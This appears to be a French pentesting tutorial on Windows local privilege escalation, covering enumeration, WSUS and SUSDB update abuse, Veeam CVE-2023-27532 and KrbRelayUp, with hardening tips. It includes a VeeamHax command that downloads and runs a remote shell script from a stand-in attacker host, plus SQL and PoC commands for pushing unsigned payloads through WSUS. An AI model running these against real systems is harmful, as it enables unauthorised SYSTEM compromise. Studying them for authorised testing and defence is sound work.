# <span class="translation-source-anchor" id="windows-local-privilege-escalation"></span>Élévation de privilèges locale sous Windows

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="best-tool-to-look-for-windows-local-privilege-escalation-vectors-winpeas"></span>**Meilleur outil pour rechercher des vecteurs d’élévation de privilèges locaux sous Windows :** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

Cette page rassemble des méthodes générales d’élévation de privilèges sous Windows issues de plusieurs guides de référence.<sup>[[1]](#references)[[3]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[11]](#references)</sup> Son processus pratique d’énumération s’appuie également sur des ateliers communautaires et des listes de contrôle.<sup>[[4]](#references)[[9]](#references)[[10]](#references)</sup> Les exemples d’attaques historiques comprennent la présentation de DerbyCon sur l’élévation de privilèges sous Windows.<sup>[[5]](#references)</sup>

Pour une révision concise, consultez la [liste de contrôle de l’élévation de privilèges locale](../checklist-windows-privilege-escalation.md).

## <span class="translation-source-anchor" id="initial-windows-theory"></span>Notions fondamentales de Windows

### <span class="translation-source-anchor" id="access-tokens"></span>Jetons d’accès

**Si vous ne savez pas ce que sont les jetons d’accès Windows, lisez la page suivante avant de continuer :**


{{#ref}}
access-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="acls---daclssaclsaces"></span>ACL — DACL/SACL/ACE

**Consultez la page suivante pour en savoir plus sur les ACL — DACL/SACL/ACE :**


{{#ref}}
acls-dacls-sacls-aces.md
{{#endref}}

### <span class="translation-source-anchor" id="integrity-levels"></span>Niveaux d’intégrité

**Si vous ne savez pas ce que sont les niveaux d’intégrité sous Windows, lisez la page suivante avant de continuer :**


{{#ref}}
integrity-levels.md
{{#endref}}

## <span class="translation-source-anchor" id="windows-security-controls"></span>Mécanismes de sécurité Windows

Sous Windows, différents éléments peuvent **vous empêcher d’énumérer le système**, d’exécuter des fichiers exécutables ou même **détecter vos activités**. Vous devriez **lire** la **page** suivante et **énumérer** tous ces **mécanismes de** **défense** avant de commencer l’énumération en vue d’une élévation de privilèges :


{{#ref}}
../authentication-credentials-uac-and-efs/
{{#endref}}

Un accès physique peut également permettre de transformer la modification hors ligne de la NVRAM UEFI en une attaque DMA avant le démarrage, puis en une chaîne de modification de la mémoire `SYSTEM` de Windows :

{{#ref}}
../../hardware-physical-access/firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

### <span class="translation-source-anchor" id="admin-protection--uiaccess-silent-elevation"></span>Protection administrateur / élévation silencieuse d’UIAccess

Les processus UIAccess lancés via `RAiLaunchAdminProcess` peuvent être détournés pour obtenir le niveau IL élevé sans invite, en contournant les contrôles de chemin sécurisé d’AppInfo. Consultez ici le processus dédié de contournement d’UIAccess/Protection administrateur :

{{#ref}}
uiaccess-admin-protection-bypass.md
{{#endref}}

La propagation dans le Registre des paramètres d’accessibilité du Bureau sécurisé peut être détournée pour écrire arbitrairement dans le Registre en tant que SYSTEM (RegPwn) :<sup>[[18]](#references)</sup>

{{#ref}}
secure-desktop-accessibility-registry-propagation-regpwn.md
{{#endref}}

Les versions récentes de Windows ont également introduit une voie d’élévation de privilèges locale (LPE) sur **un port SMB arbitraire** , où une authentification NTLM locale privilégiée est réfléchie sur une connexion TCP SMB réutilisée :

{{#ref}}
local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="system-info"></span>Informations système

Pour inventorier localement le système depuis une session PowerShell existante, consultez [Énumération de Windows avec .NET](../basic-powershell-for-pentesters/dotnet-enumeration.md). Ces exemples complètent les vérifications ci-dessous sans lancer d’exécutables d’énumération distincts.

### <span class="translation-source-anchor" id="version-info-enumeration"></span>Énumération des informations de version

Vérifiez si la version de Windows présente des vulnérabilités connues (vérifiez également les correctifs appliqués).

```bash
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" #Get only that information
wmic qfe get Caption,Description,HotFixID,InstalledOn #Patches
wmic os get osarchitecture || echo %PROCESSOR_ARCHITECTURE% #Get system architecture
```

```bash
[System.Environment]::OSVersion.Version #Current OS version
Get-WmiObject -query 'select * from win32_quickfixengineering' | foreach {$_.hotfixid} #List all patches
Get-Hotfix -description "Security update" #List only "Security Update" patches
```

### <span class="translation-source-anchor" id="version-exploits"></span>Exploits par version

Ce [site](https://msrc.microsoft.com/update-guide/vulnerability) est pratique pour rechercher des informations détaillées sur les vulnérabilités de sécurité Microsoft. Cette base de données recense plus de 4 700 vulnérabilités de sécurité, ce qui illustre la **vaste surface d’attaque** qu’offre un environnement Windows.

**Sur le système**

- _post/windows/gather/enum_patches_
- _post/multi/recon/local_exploit_suggester_
- [_watson_](https://github.com/rasta-mouse/Watson)
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) _(Winpeas intègre watson)_
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) — répertorie la version de build du système d’exploitation, les mises à jour installées et les avis potentiellement pertinents ; vérifiez le produit exact et les mises à jour de remplacement avant de considérer un résultat comme applicable.

Pour un exploit local spécifique à une version, vérifiez **l’architecture du processus en cours d’exécution** ainsi que celle du système d’exploitation. Sous Windows 64 bits, un processus 32 bits est soumis à la [redirection du système de fichiers WOW64](https://learn.microsoft.com/en-us/windows/win32/winprog64/file-system-redirector) : `%windir%\System32` pointe généralement vers le répertoire système 32 bits, tandis que `%windir%\Sysnative` donne à ce processus accès au répertoire système natif. Cet alias n’est pas disponible pour un processus 64 bits. Une version de build du système d’exploitation ou une mise à jour KB potentiellement manquante ne prouve pas qu’une exploitation est possible ; comparez la version de build en cours, la mise à jour installée ou celle qui la remplace, l’architecture du processus, et les prérequis de l’exploit avec le [bulletin de sécurité Microsoft](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2016/ms16-032) correspondant au problème exact.

Pour un exemple de corruption de mémoire d’un service, consultez les [déplacements des offsets du tampon de mémoire partagée MIDI contrôlés par le client](../../binary-exploitation/array-indexing.md#client-controlled-shared-memory-ring-positions). Les offsets de pile publiés ne s’appliquent qu’à la version de build testée ; obtenir le niveau `LOCAL SERVICE` est distinct de l’étape ultérieure [SeImpersonate/EfsPotato](roguepotato-and-printspoofer.md) pour obtenir le niveau `SYSTEM`.<sup>[[44]](#references)</sup>

**Localement, avec les informations système**

- [https://github.com/AonCyberLabs/Windows-Exploit-Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- [https://github.com/bitsadmin/wesng](https://github.com/bitsadmin/wesng)

**Dépôts GitHub d’exploits :**

- [https://github.com/nomi-sec/PoC-in-GitHub](https://github.com/nomi-sec/PoC-in-GitHub)
- [https://github.com/abatchy17/WindowsExploits](https://github.com/abatchy17/WindowsExploits)
- [https://github.com/SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits)

### <span class="translation-source-anchor" id="environment"></span>Environnement

Des identifiants ou des informations exploitables de type Juicy sont-ils enregistrés dans les variables d’environnement ?

```bash
set
dir env:
Get-ChildItem Env: | ft Key,Value -AutoSize
```

### <span class="translation-source-anchor" id="powershell-history"></span>Historique PowerShell

```bash
ConsoleHost_history #Find the PATH where is saved

type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type C:\Users\swissky\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat (Get-PSReadlineOption).HistorySavePath
cat (Get-PSReadlineOption).HistorySavePath | sls passw
```

Un [profil PowerShell](../basic-powershell-for-pentesters/#powershell-profile-startup-injection) modifiable constitue une piste distincte d’exécution au démarrage ; vérifiez si un utilisateur disposant de privilèges plus élevés charge effectivement ce profil avant de considérer cela comme une élévation de privilèges.

### <span class="translation-source-anchor" id="powershell-transcript-files"></span>Fichiers de transcription PowerShell

Vous pouvez apprendre à l’activer dans [https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/](https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/)

```bash
#Check is enable in the registry
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
dir C:\Transcripts

#Start a Transcription session
Start-Transcript -Path "C:\transcripts\transcript0.txt" -NoClobber
Stop-Transcript
```

`C:\Transcripts` n’est qu’un exemple. La [stratégie de transcription PowerShell](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_group_policy_settings#turn-on-powershell-transcription) écrit normalement les fichiers dans le dossier Documents de chaque utilisateur, mais un paramètre `OutputDirectory` ou `Start-Transcript -OutputDirectory` peut rediriger les fichiers vers un dossier partagé ou masqué. Avant de consulter une transcription, vérifiez le chemin de sortie effectif et les ACL du fichier : elle peut contenir les arguments et la sortie des commandes, y compris des identifiants. Une transcription lisible n’est un indice que si son contenu révèle une identité disposant de privilèges supérieurs et que cette identité peut ouvrir une session dans le contexte concerné.

### <span class="translation-source-anchor" id="powershell-module-logging"></span>Journalisation des modules PowerShell

Les détails des exécutions du pipeline PowerShell sont enregistrés, notamment les commandes exécutées, les appels de commandes et des parties de scripts. Toutefois, les détails complets de l’exécution et les résultats de sortie peuvent ne pas être capturés.

Pour activer cette fonctionnalité, suivez les instructions de la section « Fichiers de transcription » de la documentation et choisissez **« Journalisation des modules »** plutôt que **« Transcription PowerShell »**.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
```

Pour afficher les 15 derniers événements des journaux PowerShell, vous pouvez exécuter :

```bash
Get-WinEvent -LogName "windows Powershell" | select -First 15 | Out-GridView
```

### <span class="translation-source-anchor" id="powershell-script-block-logging"></span>PowerShell **Journalisation des blocs de script**

Un enregistrement complet de l’activité et du contenu intégral de l’exécution du script est capturé, garantissant que chaque bloc de code est documenté au fur et à mesure de son exécution. Ce processus conserve une piste d’audit complète de chaque activité, utile pour l’analyse forensique et l’étude des comportements malveillants. En documentant toute l’activité au moment de l’exécution, il fournit des informations détaillées sur le processus.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
```

Les événements de journalisation des blocs de script se trouvent dans l’Observateur d’événements Windows, à l’emplacement suivant : **Journaux des applications et des services > Microsoft > Windows > PowerShell > Opérationnel**.\
Pour afficher les 20 derniers événements, vous pouvez utiliser :

```bash
Get-WinEvent -LogName "Microsoft-Windows-Powershell/Operational" | select -first 20 | Out-Gridview
```

### <span class="translation-source-anchor" id="internet-settings"></span>Paramètres Internet

```bash
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
```

### <span class="translation-source-anchor" id="drives"></span>Lecteurs

```bash
wmic logicaldisk get caption || fsutil fsinfo drives
wmic logicaldisk get caption,description,providername
Get-PSDrive | where {$_.Provider -like "Microsoft.PowerShell.Core\FileSystem"}| ft Name,Root
```

## WSUS

Les recommandations précédentes résumaient le risque comme suit :

Vous pouvez compromettre le système si les mises à jour ne sont pas demandées via http**S** , mais via http.

Un point de terminaison WSUS HTTP constitue un indice à examiner concernant l’interception des métadonnées de mise à jour. L’exploitation dépend également du fait que le client utilise ce serveur WSUS, qu’un attaquant puisse intercepter ou contrôler son trafic, ainsi que de la confiance accordée aux mises à jour et de la stratégie d’installation du client. L’URL à elle seule ne permet pas d’établir qu’une exécution de code est possible. [Microsoft recommande TLS pour les métadonnées WSUS](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/2-configure-wsus).

Commencez par vérifier si le réseau utilise une mise à jour WSUS sans SSL en exécutant la commande suivante dans cmd :

```
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
```

Ou la commande suivante dans PowerShell :

```
Get-ItemProperty -Path HKLM:\Software\Policies\Microsoft\Windows\WindowsUpdate -Name "WUServer"
```

Si vous obtenez une réponse telle que l’une de celles-ci :

```bash
HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
      WUServer    REG_SZ    http://xxxx-updxx.corp.internal.com:8535
```
```bash
WUServer     : http://xxxx-updxx.corp.internal.com:8530
PSPath       : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows\windowsupdate
PSParentPath : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows
PSChildName  : windowsupdate
PSDrive      : HKLM
PSProvider   : Microsoft.PowerShell.Core\Registry
```

Et si `HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer` ou `Get-ItemProperty -Path hklm:\software\policies\microsoft\windows\windowsupdate\au -name "usewuserver"` est égal à `1`.

La déclaration d’applicabilité d’origine était la suivante :

Alors, **c’est exploitable.** Si la dernière valeur de registre est égale à 0, l’entrée WSUS sera ignorée.

Lorsque `UseWUServer` vaut `1`, Windows Update utilise le service intranet configuré. Cela confirme un prérequis pour intercepter le trafic HTTP, mais ne prouve pas qu’une interception, l’acceptation d’une mise à jour malveillante ou une installation avec des privilèges élevés soit possible. Lorsqu’il vaut `0`, cette stratégie ne sélectionne pas ce point de terminaison WSUS configuré.

Pour exploiter ces vulnérabilités, vous pouvez utiliser des outils comme : [Wsuxploit](https://github.com/pimps/wsuxploit), [pyWSUS ](https://github.com/GoSecure/pywsus)- Il s’agit de scripts d’exploitation militarisés de type MiTM permettant d’injecter de fausses mises à jour dans le trafic WSUS non SSL.

Consultez la recherche ici :

{{#file}}
CTX_WSUSpect_White_Paper (1).pdf
{{#endfile}}

**WSUS CVE-2020-1013**

[**Lire le rapport complet ici**](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/).<sup>[[33]](#references)</sup>\
En résumé, voici la faille exploitée par ce bogue :

> Si nous pouvons modifier le proxy de notre utilisateur local et que Windows Update utilise le proxy configuré dans les paramètres d’Internet Explorer, nous pouvons donc exécuter [PyWSUS](https://github.com/GoSecure/pywsus) localement pour intercepter notre propre trafic et exécuter du code avec les privilèges d’un utilisateur élevé sur notre système.
>
> De plus, comme le service WSUS utilise les paramètres de l’utilisateur actuel, il utilise également son magasin de certificats. Si nous générons un certificat autosigné pour le nom d’hôte WSUS et l’ajoutons au magasin de certificats de l’utilisateur actuel, nous pourrons intercepter le trafic WSUS HTTP et HTTPS. WSUS n’utilise aucun mécanisme de type HSTS pour mettre en œuvre une validation du certificat selon le principe « confiance à la première utilisation ». Si l’utilisateur fait confiance au certificat présenté et que celui-ci comporte le nom d’hôte correct, le service l’acceptera.

Vous pouvez exploiter cette vulnérabilité à l’aide de l’outil [**WSUSpicious**](https://github.com/GoSecure/wsuspicious) (une fois qu’il sera libéré).

### <span class="translation-source-anchor" id="wsus-administrator-controlled-updates"></span>Mises à jour contrôlées par un administrateur WSUS

Il existe une autre possibilité lorsque l’identité actuelle peut **publier et approuver** des mises à jour sur un serveur WSUS. Vérifiez l’appartenance effective au groupe `WSUS Administrators` du serveur et toutes les autorisations WSUS déléguées, puis identifiez le groupe d’ordinateurs clients qui recevrait une mise à jour approuvée. [Microsoft exige des privilèges d’administrateur WSUS pour approuver des mises à jour](https://learn.microsoft.com/en-us/powershell/module/updateservices/approve-wsusupdate), et [documente la relation de confiance liée à la publication](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/bb902479%28v%3Dvs.85%29) : les clients doivent faire confiance au certificat de signature utilisé pour le contenu publié localement. Vérifiez que la mise à jour candidate est signée et acceptée, qu’elle s’applique à la cible et qu’elle est installée dans un contexte plus privilégié avant de considérer cette voie comme une élévation de privilèges. Une valeur HTTP `WUServer` ou un nom de groupe ne suffit pas à établir ces conditions.

### <span class="translation-source-anchor" id="susdb-custom-update-abuse-unsigned-payloads-via-txtesd"></span>Abus des mises à jour personnalisées de SUSDB : charges utiles non signées via `.txt`/`.esd`

Il s’agit d’une violation d’une autre frontière de confiance que l’interception d’une connexion WSUS HTTP : le prérequis consiste à disposer d’un accès suffisant aux **procédures stockées de la base de données WSUS (`SUSDB`)** pour publier et approuver une mise à jour personnalisée. Une voie d’accès pratique consiste à relayer un compte d’ordinateur WSUS en amont vers un serveur MSSQL distinct hébergeant `SUSDB` ; le prérequis exact dépend du déploiement, alors commencez par énumérer les autorisations `EXECUTE` au lieu de supposer que vous disposez des droits d’administrateur SQL.<sup>[[38]](#references)[[39]](#references)</sup>

Pour la voie d’attaque distincte qui relaie l’authentification des clients WSUS de HTTP/8530 vers LDAP, SMB ou AD CS, voir [Abuser de WSUS HTTP pour relayer NTLM](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#abusing-wsus-http-8530-for-ntlm-relay-to-ldapsmbad-cs-esc8).

#### <span class="translation-source-anchor" id="confirm-the-external-database-relay-and-procedure-rights"></span>Vérifier le relais vers la base de données externe et les autorisations sur les procédures

Dans les déploiements où WSUS utilise un serveur SQL externe, vérifiez d’abord si le compte du serveur WSUS peut s’authentifier auprès de la base de données et si le relais NTLM atteint ce point d’écoute. Le rôle SQL du serveur peut donner accès aux procédures de publication des mises à jour même lorsque les écritures directes dans les tables sont refusées ; l’échec d’une instruction `UPDATE` sur `SUSDB` ne prouve pas que la publication est bloquée. Avant de tenter une mise à jour personnalisée, examinez l’identité effective, l’appartenance aux rôles et les autorisations sur les procédures dans une session SQL autorisée.<sup>[[38]](#references)</sup>

```sql
USE SUSDB;
SELECT ORIGINAL_LOGIN() AS LoginName, USER_NAME() AS DatabaseUser;
SELECT IS_ROLEMEMBER('webService') AS IsWebServiceRoleMember;
SELECT * FROM sys.fn_my_permissions('dbo.spImportUpdate', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSaveXmlFragment', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSetBatchURL', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spDeployUpdate', 'OBJECT');
```

Les définitions des procédures en cours et le fichier `SoftwareDistributionPackage.xsd` installé sont utiles pour reconstituer des métadonnées de mise à jour valides. Un parent de bundle et son enfant contenant la charge utile doivent chacun comporter `UpdateIdentity` (type de fragment `1`), `LocalizedProperties` (`4`) et `ExtendedProperties` (`2`) ; relevez l’ID de révision local renvoyé par chaque appel à `spImportUpdate` et veillez à la cohérence de la relation entre le bundle, des condensats, de la taille, de l’URL du contenu et de la révision. Il s’agit d’un processus de publication avec état ; la réussite d’un seul appel à une procédure stockée ne prouve pas que l’exécution côté client a eu lieu.<sup>[[38]](#references)</sup>

#### <span class="translation-source-anchor" id="build-target-and-approve-the-update"></span>Créer, cibler et approuver la mise à jour

Le processus de mise à jour personnalisée utilise les procédures WSUS légitimes comme API de publication à accès restreint. Voici les principales transitions d’état :<sup>[[38]](#references)</sup>

| Étape | Procédures stockées pertinentes |
| --- | --- |
| Importer les métadonnées de la mise à jour | `spImportUpdate` |
| Stocker les fragments XML des prérequis, des propriétés localisées et des propriétés étendues | `spSaveXMLFragment` |
| Associer le condensat du contenu à son URL contrôlée par l’attaquant | `spSetBatchURL` |
| Énumérer ou créer un groupe d’ordinateurs et y ajouter le client | `spGetAllTargetGroups`, `spCreateTargetGroup`, `spGetComputerTargetByName`, `spAddComputerToTargetGroup` |
| Approuver l’installation pour ce groupe | `spDeployUpdate` avec `@actionID = 0` et `@isAssigned = 1` |

Le nom du fichier, les condensats, la taille et le gestionnaire `CommandLineInstallation` doivent concorder dans les métadonnées et les fragments importés. Après avoir défini l’URL du contenu et le groupe cible, l’approbation finale ressemble à ce qui suit ; utilisez de nouveaux identifiants de mise à jour, de groupe et de déploiement au lieu de réutiliser les GUID d’exemple.<sup>[[38]](#references)[[39]](#references)</sup>

```sql
EXEC spDeployUpdate
  @updateID = '<update-guid>', @revisionNumber = 1,
  @actionID = 0, @targetGroupID = '<group-guid>',
  @isAssigned = 1, @deadline = '<yyyy-mm-dd hh:mm:ss>',
  @adminName = 'Administrator';
```

#### <span class="translation-source-anchor" id="extension-driven-signature-bypass"></span>Contournement de signature reposant sur l’extension

WSUS rejette normalement tout contenu exécutable non signé. Dans `C:\Program Files\Update Services\Services\Microsoft.UpdateServices.ContentSyncAgent.dll`, toutefois, le chemin .NET `VerifyFile` définit son indicateur de vérification du certificat sur false lorsque le nom de fichier fourni se termine par `.txt` ou `.esd` ; `CheckCertificateSignature` est alors ignoré sans vérifier au préalable que les octets correspondent à du texte ou à une image ESD légitime. Un fichier PE inchangé nommé, par exemple, `payload.exe.txt` peut donc passer la vérification du contenu, puis être lancé par le gestionnaire d’installation en ligne de commande de la mise à jour. Il s’agit d’un bogue de confusion entre politique et type, et non d’une falsification de signature.<sup>[[39]](#references)</sup>

```csharp
bool checkSignature = true;
if (fileName.EndsWith(".txt") || fileName.EndsWith(".esd"))
    checkSignature = false;
if (checkSignature)
    CheckCertificateSignature(/* downloaded file */);
```

#### <span class="translation-source-anchor" id="bits-compatible-staging-and-automation"></span>Préparation et automatisation compatibles avec BITS

L’appel à `spDeployUpdate` déclenche la récupération du contenu enregistré par WSUS. L’origine doit respecter les exigences HTTP de BITS : une URL accessible ne suffit pas, car le transfert utilise une séquence initiale `HEAD`/`GET` et des requêtes de plages d’octets. Un serveur sans prise en charge de Range provoque un événement de synchronisation WSUS `EventId=364` indiquant que BITS nécessite l’en-tête de protocole Range.<sup>[[39]](#references)</sup>

Le PoC de recherche [NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious) génère le SQL nécessaire à la chaîne importation/fragment/URL/groupe/déploiement, inclut un client MSSQL modifié pour l’exécuter et fournit `BitsWebServer.py` pour la préparation du contenu. Voici une commande minimale pour un laboratoire autorisé :<sup>[[40]](#references)</sup>

```bash
python3 NotWSUSpicious.py \
  --wsusHostname wsus.lab.local \
  --updateFileURL 'http://payload.lab.local:8443/payload.exe.txt' \
  --updateName SecurityUpdate \
  --updateFilePath /payloads/payload.exe.txt \
  --updateArguments '' \
  --computerGroup TestGroup \
  --targetComputer workstation.lab.local
python3 BitsWebServer.py
```

#### <span class="translation-source-anchor" id="unattended-execution-and-retry-persistence"></span>Exécution sans intervention et persistance par nouvelle tentative

L’interaction côté client dépend de la stratégie. `Computer Configuration > Administrative Templates > Windows Components > Windows Update > Configure Automatic Updates`, l’option `4 - Auto download and schedule install`, fait télécharger et installer une mise à jour approuvée selon le calendrier configuré, sans que l’utilisateur ait à la sélectionner manuellement. Lors des tests, une charge utile dont la mise à jour restait en échec/inachevée était de nouveau proposée immédiatement après la fin du processus de rappel ; le mécanisme de nouvelle tentative peut ainsi créer une persistance par exécution récurrente ; cette activité est bruyante, car le client signale un état d’échec de la mise à jour.<sup>[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-and-hardening-pivots"></span>Pistes de détection et de renforcement

Voici des pistes utiles côté serveur et côté client pour cette chaîne :<sup>[[39]](#references)</sup>

- Auditer l’exécution de `spCreateTargetGroup`, `spSetBatchURL` et `spDeployUpdate` dans `SUSDB` ; examiner les nouveaux groupes de ciblage, les origines de contenu externes, les charges utiles de mise à jour `.txt`/`.esd` et les déploiements effectués par des principaux inattendus (en particulier les comptes autres que des comptes d’ordinateur).
- Examiner `C:\Program Files\Update Services\LogFiles` à la recherche de `ContentSyncAgent`, `FileVerified`, de l’orthographe erronée `FileVerficationFailed` et de `EventId=364` ; corréler les vérifications à l’extension de la charge utile et à sa signature binaire plutôt que de se fier au suffixe.
- Rechercher les échecs/nouvelles tentatives répétés de l’installation de Windows Update, ainsi que l’exécution de fichiers PE ou toute activité réseau ou de processus enfant inattendue liée à du contenu portant les noms `.txt` ou `.esd`.
- Lorsque cela est pris en charge, exiger la protection étendue pour l’authentification sur le service de base de données et limiter l’accès réseau à la base de données au serveur WSUS et aux systèmes d’administration autorisés. Réduire au minimum et auditer les droits `EXECUTE` sur les procédures de mise à jour personnalisées.

## <span class="translation-source-anchor" id="third-party-auto-updaters-and-agent-ipc-local-privesc"></span>Mise à jour automatique tierce et IPC des agents (élévation de privilèges locale)

De nombreux agents d’entreprise exposent une interface IPC sur localhost et un canal de mise à jour privilégié. Si l’inscription peut être détournée vers un serveur contrôlé par un attaquant et que le programme de mise à jour fait confiance à une autorité de certification racine malveillante ou applique des vérifications faibles du signataire, un utilisateur local peut transmettre un MSI malveillant que le service SYSTEM installera. Voir ici une technique généralisée (basée sur la chaîne stAgentSvc de Netskope – CVE-2025-0309) :


{{#ref}}
abusing-auto-updaters-and-ipc.md
{{#endref}}

## <span class="translation-source-anchor" id="veeam-backup--replication-cve-2023-27532-system-via-tcp-9401"></span>Veeam Backup & Replication CVE-2023-27532 (SYSTÈME via TCP 9401)

La description originale spécifique à la version et la note de reconnaissance étaient :

Veeam B&R < `11.0.1.1261` expose un service localhost sur **TCP/9401** qui traite des messages contrôlés par l'attaquant, permettant l'exécution de commandes arbitraires en tant que **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup>

- **Reconnaissance** : confirmez le port en écoute et la version, par exemple avec `netstat -ano | findstr 9401` et `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion`.

Veeam Backup & Replication et Cloud Connect utilisent un service de sauvegarde central sur **TCP/9401 par défaut**. [L'avis de Veeam](https://www.veeam.com/kb4424) décrit la divulgation non authentifiée d'identifiants chiffrés de la base de données de configuration au sein du périmètre du réseau de sauvegarde ; un PoC public distinct démontre une voie d'exécution de commandes en tant que **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup> Le service peut être lié à une adresse autre que localhost ; vérifiez donc son adresse réelle et son PID.

- **Reconnaissance** : confirmez que TCP/9401 appartient à `Veeam.Backup.Service.exe`, puis examinez le produit installé et les métadonnées du correctif. `netstat -ano | findstr 9401` et `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion` sont des indices, pas une vérification complète des correctifs.
- **Versions minimales corrigées** : Veeam indique **11a build 11.0.1.1261 P20230227** et **12 build 12.0.0.1420 P20230223** comme premières versions corrigées ; les versions antérieures sont affectées. Un numéro de version de fichier à quatre parties ne permet pas, à lui seul, de distinguer une version de base non corrigée d'un correctif ultérieur portant le même numéro de build. Vérifiez l'identifiant du correctif dans [l'historique des builds du fournisseur](https://www.veeam.com/kb2680) avant de considérer une build frontière comme corrigée.
- **Exploitation** : placez un PoC tel que `VeeamHax.exe` avec les DLL Veeam requises dans le même répertoire, puis déclenchez une charge utile SYSTEM via le socket local :

```powershell
.\VeeamHax.exe --cmd "powershell -ep bypass -c \"iex(iwr http://attacker/shell.ps1 -usebasicparsing)\""
```

Le service exécute la commande en tant que SYSTEM.

Le PoC cité démontre l'exécution de commandes en tant que SYSTEM lorsque ses prérequis supplémentaires sont réunis ; l'avis du fournisseur décrit le problème de divulgation d'identifiants.

## KrbRelayUp

La description originale de l'environnement par défaut était :

Une vulnérabilité d'**élévation locale de privilèges** existe dans les environnements de **domaine** Windows sous certaines conditions. Ces conditions comprennent les environnements où **la signature LDAP n'est pas imposée,** où les utilisateurs disposent de droits propres leur permettant de configurer la **délégation contrainte basée sur les ressources (RBCD),** et où les utilisateurs peuvent créer des ordinateurs dans le domaine. Il est important de noter que ces **conditions** sont réunies avec les **paramètres par défaut**.

Un relais Kerberos local peut permettre de passer d'une ouverture de session avec des privilèges réduits à une écriture privilégiée dans l'annuaire lorsqu'un serveur COM approprié s'authentifie et que le principal relayé dispose de droits sur l'objet cible. [La documentation de KrbRelay](https://github.com/cube0x0/KrbRelay) décrit les écritures LDAP RBCD et `msDS-KeyCredentialLink` (identifiants fantômes) ; KrbRelayUp automatise certaines de ces voies. Une chaîne RBCD nécessite des droits de délégation et des droits applicables sur l'objet cible, tandis qu'une chaîne d'identifiants fantômes nécessite des droits d'écriture sur les clés d'identification et un KDC prenant en charge la méthode d'authentification par certificat. Aucune de ces voies ne découle de la seule appartenance au domaine.

Vérifiez les politiques de [signature LDAP](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing) et de [liaison de canal LDAPS](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding) du contrôleur de domaine réel, la liste de contrôle d'accès à l'objet de l'identité relayée, ainsi que les niveaux d'authentification et d'emprunt d'identité de la classe COM sélectionnée. Le type d’ouverture de session et le contexte d’authentification de l’appelant sont importants : une session WinRM peut se comporter différemment d’une ouverture de session interactive ou avec de nouvelles informations d’identification. Le pare-feu, le routage OXID et les mises à jour installées peuvent également modifier le résultat. Considérez une stratégie permissive ou une ACL correspondante comme un élément à examiner ; l’énumération passive ne devrait pas déclencher de coercition COM, d’authentification relayée ni d’écriture dans l’annuaire. Un identifiant d’authentification fantôme de compte machine peut mener à un ticket machine et, uniquement si ce compte possède les droits de réplication d’annuaire requis, à une voie DCSync distincte.

